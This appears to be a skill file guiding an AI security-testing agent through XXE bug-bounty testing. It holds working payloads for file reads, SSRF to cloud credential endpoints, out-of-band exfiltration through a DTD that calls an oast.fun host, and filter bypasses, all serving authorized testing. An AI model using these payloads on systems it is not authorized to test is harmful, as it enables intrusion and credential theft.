---
name: xxe
description: XXE testing for external entity injection, file disclosure, and SSRF via XML parsers
---

# XXE

XML External Entity injection is a parser-level failure that enables local file reads, SSRF to internal control planes, denial-of-service via entity expansion, and in some stacks, code execution through XInclude/XSLT or language-specific wrappers. Treat every XML input as untrusted until the parser is proven hardened.

## Attack Surface

**Capabilities**
- File disclosure: read server files and configuration
- SSRF: reach metadata services, internal admin panels, service ports
- DoS: entity expansion (billion laughs), external resource amplification

**Injection Surfaces**
- REST/SOAP/SAML/XML-RPC, file uploads (SVG, Office)
- PDF generators, build/report pipelines, config importers

**Transclusion**
- XInclude and XSLT `document()` loading external resources

## High-Value Targets

**File Uploads**
- SVG/MathML, Office (docx/xlsx/ods/odt), XML-based archives
- Android/iOS plist, project config imports

**Protocols**
- SOAP/XML-RPC/WebDAV/SAML (ACS endpoints)
- RSS/Atom feeds, server-side renderers and converters

**Hidden Paths**
- Parameters: "xml", "upload", "import", "transform", "xslt", "xsl", "xinclude"
- Processing-instruction headers

## Detection Channels

### Direct

- Inline disclosure of entity content in the HTTP response, transformed output, or error pages

### Error-Based

- Coerce parser errors that leak path fragments or file content via interpolated messages

### OAST

- Blind XXE via parameter entities and external DTDs; confirm with DNS/HTTP callbacks
- Encode data into request paths/parameters to exfiltrate small secrets (hostnames, tokens)
- Use `interactsh-client -v` for the callback domain. Reference it as the
  external DTD host (e.g. `<!ENTITY % ex SYSTEM "http://xyz.oast.fun/x.dtd">`)
  and read the DNS/HTTP hit on the interactsh stdout.

### Timing

- Fetch slow or unroutable resources to produce measurable latency differences (connect vs read timeouts)

## Core Payloads

### Local File

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<r>&xxe;</r>
```

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<r>&xxe;</r>
```

### SSRF

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "http://127.0.0.1:2375/version">]>
<r>&xxe;</r>
```

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI">]>
<r>&xxe;</r>
```

### OOB Parameter Entity

```xml
<!DOCTYPE x [<!ENTITY % dtd SYSTEM "http://<dtd-host>/evil.dtd"> %dtd;]>
```

evil.dtd:
```xml
<!ENTITY % f SYSTEM "file:///etc/hostname">
<!ENTITY % e "<!ENTITY &#x25; exfil SYSTEM 'http://%f;.<id>.oast.fun/'>">
%e; %exfil;
```

**Where the DTD lives.** interactsh logs hits but cannot serve your file. An
interactsh hit on the DTD request already proves the parser resolves external
entities (blind XXE, SSRF-grade). To exfiltrate data the DTD must be fetchable
by the target:

1. PHP/libxml: inline it — `SYSTEM "data://text/plain;base64,<base64 of evil.dtd>"`.
2. Upload it to the target itself (attachment, avatar with a `.dtd`/`.txt` name, any feature that returns a public URL) and point `SYSTEM` there.
3. No egress or no hosting: use a local DTD for error-based exfiltration (below).
4. Otherwise report the proven blind XXE with the callback and say exfil needs a hosted DTD.

### Error-based via a local DTD (no egress, no hosting)

Redefine a parameter entity declared in a DTD already on the server so the file
content lands in a parser error. Linux with GNOME/yelp docs:

```xml
<!DOCTYPE x [
<!ENTITY % local SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/hostname">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
'>
%local;
]>
<x/>
```

Other candidates (try each path; a "file not found" vs a different error tells
you which exists): `/usr/share/xml/fontconfig/fonts.dtd` (entity `expr`),
`/usr/share/xml/scrollkeeper/dtds/scrollkeeper-omf.dtd` (`url.attribute.class`),
Windows `C:\Windows\System32\wbem\xml\cim20.dtd` (`SuperClass`).

## Key Vulnerabilities

### Parameter Entities

- Use parameter entities in the DTD subset to define secondary entities that exfiltrate content
- Works even when general entities are sanitized in the XML tree

### XInclude

```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</root>
```

Effective where entity resolution is blocked but XInclude remains enabled in the pipeline.

### XSLT Document

XSLT processors can fetch external resources via `document()`:

```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('file:///etc/passwd')"/>
  </xsl:template>
</xsl:stylesheet>
```

Targets: transform endpoints, reporting engines (XSLT/Jasper/FOP), xml-stylesheet PI consumers.

### Protocol Wrappers

- Java: `jar:`, `netdoc:`
- PHP: `php://filter`, `expect://` (when module enabled)
- Gopher: craft raw requests to Redis/FCGI when client allows non-HTTP schemes

## Bypass Techniques

**Encoding Variants**
- UTF-16/UTF-7 declarations, mixed newlines
- CDATA and comments to evade naive filters

**DOCTYPE Variants**
- PUBLIC vs SYSTEM, mixed case `<!DoCtYpE>`
- Internal vs external subsets, multi-DOCTYPE edge handling

**Network Controls**
- If network blocked but filesystem readable, pivot to local file disclosure
- If files blocked but network open, pivot to SSRF/OAST

## Special Contexts

### SOAP

A DOCTYPE is only legal before the root element, so it goes above the envelope
and the entity is used inside a field the response echoes:

```xml
<?xml version="1.0"?>
<!DOCTYPE soap:Envelope [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body><getUser><id>&xxe;</id></getUser></soap:Body>
</soap:Envelope>
```

Parsers that reject a DOCTYPE in SOAP may still honour XInclude inside the body.

### SAML

- Assertions are XML-signed, but upstream XML parsers prior to signature verification may still process entities/XInclude
- Test ACS endpoints with minimal probes

### SVG and Renderers

- Inline SVG and server-side SVG→PNG/PDF renderers process XML
- Attempt local file reads via entities/XInclude

### Office Docs

- OOXML (docx/xlsx/pptx) are ZIPs containing XML
- Insert payloads into document.xml, rels, or drawing XML and repackage

## Testing Methodology

1. **Inventory consumers** - Endpoints, upload parsers, background jobs, CLI tools, converters, third-party SDKs
2. **Capability probes** - Does parser accept DOCTYPE? Resolve external entities? Allow network access? Support XInclude/XSLT?
3. **Establish oracle** - Error shape, length/ETag diffs, OAST callbacks
4. **Escalate** - Targeted file/SSRF payloads
5. **Validate parity** - Same parser options must hold across REST, SOAP, SAML, file uploads, and background jobs

## False Positives

- DOCTYPE accepted but entities not resolved and no transclusion reachable
- Filters or sandboxes that emit entity strings literally (no IO performed)
- Mocks/stubs that simulate success without network/file access
- XML processed only client-side (no server parse)

## Pro Tips

1. Prefer OAST first; it is the quietest confirmation in production-like paths
2. When content is sanitized, use error-based and length/ETag diffs
3. Probe XInclude/XSLT; they often remain enabled after entity resolution is disabled
4. Aim SSRF at internal well-known ports (kubelet, Docker, Redis, metadata) before public hosts
5. In uploads, repackage OOXML/SVG rather than standalone XML; many apps parse these implicitly
6. Keep payloads minimal; avoid noisy billion-laughs unless specifically testing DoS
7. Test background processors separately; they often use different parser settings
8. Validate parser options in code/config; do not rely on WAFs to block DOCTYPE
9. Combine with path traversal and deserialization where XML touches downstream systems
10. Document exact parser behavior per stack; defenses must match real libraries and flags

## Probe → signal

Anywhere XML is parsed: SOAP, SAML, RSS/Atom, sitemap imports, SVG, Office
documents (DOCX/XLSX/PPTX), XMP metadata in images, GPX/KML, and JSON endpoints
that accept `Content-Type: application/xml` if you switch it.

| Probe | Vulnerable signal |
|---|---|
| Content-type switch: send the JSON body as equivalent XML | parsed (errors mention XML) |
| Internal entity: `<!DOCTYPE x [<!ENTITY t "BAZ42">]><r>&t;</r>` | `BAZ42` reflected → DTDs processed |
| File read: `<!ENTITY t SYSTEM "file:///etc/hostname">` | file content reflected |
| Blind OOB: `<!DOCTYPE x [<!ENTITY % p SYSTEM "http://<id>.oast/x.dtd"> %p;]>` | HTTP/DNS hit (then exfil via your DTD) |
| Error-based: local DTD reuse (`/usr/share/yelp/dtd/docbookx.dtd`) to put file content in an error | content in error message (no egress needed) |
| XInclude (no DOCTYPE control): `<x xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/hostname"/></x>` | content reflected |
| SVG upload: `<svg ...><!DOCTYPE ...>` | content in rendered/processed output |
| DOCX/XLSX: inject DOCTYPE into `word/document.xml` / `[Content_Types].xml`, re-zip | OOB hit when the document is processed |
| SSRF via XXE: `SYSTEM "http://169.254.169.254/..."` | internal content |

More in `exploitation/advanced_techniques` (XXE — advanced) and
`search_payload_reference(query="xxe oob dtd", topic="xxe")`.

## Real-world patterns

`search_disclosed_reports(query="xxe <format>", vuln_class="xxe")`:

- Starbucks #500515 — XXE on an ASPX endpoint.
- X/Twitter #248668 — XXE in the SXMP processor.
- DuckDuckGo #486732 — blind XXE bypassing an earlier fix.
- Informatica #836877 — XXE through XMP metadata in a JPEG.
- Semrush #312543 — XXE in Site Audit exposing files and directories.

## Proof standard (Baz)

- Harmless file read (`/etc/hostname`) or an OOB hit with your unique token; the full XML you sent.
- For blind: your DTD file contents and the listener log showing the exfiltrated value (or, with no hosted DTD, the DTD-fetch callback alone, reported as blind XXE).
- Name every path that parses the same XML (upload, SOAP, import, SAML) where it reproduces.

## Triage reality

- Low: entity expansion without file/SSRF reach ("billion laughs" DoS — usually out of scope).
- High/critical: file read, SSRF to internal/metadata, especially pre-auth.
## Tells from disclosed reports
- **Hidden XML parsers:** PowerPoint and Office uploads (OX), XMP metadata in JPEG (Informatica), SVG avatars (Zivver, VK), WebDAV PROPFIND/PROPPATCH (Mail.ru), autodiscover endpoints, SXMP and SMS gateways, IVR systems.
- **Blind and OOB variants** pay when they read a file or reach internal hosts. Plain DTD fetching alone is low.
